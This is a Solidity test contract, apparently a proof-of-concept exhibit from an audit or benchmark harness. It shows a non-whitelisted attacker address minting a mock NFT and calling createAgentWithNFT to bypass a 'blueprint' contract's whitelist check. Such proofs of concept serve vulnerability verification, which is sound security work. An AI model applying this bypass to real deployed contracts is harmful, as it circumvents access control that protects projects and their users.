// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            url,
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "whitelist bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created for non-whitelisted attacker"
        );
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist status unexpectedly changed");
    }
}
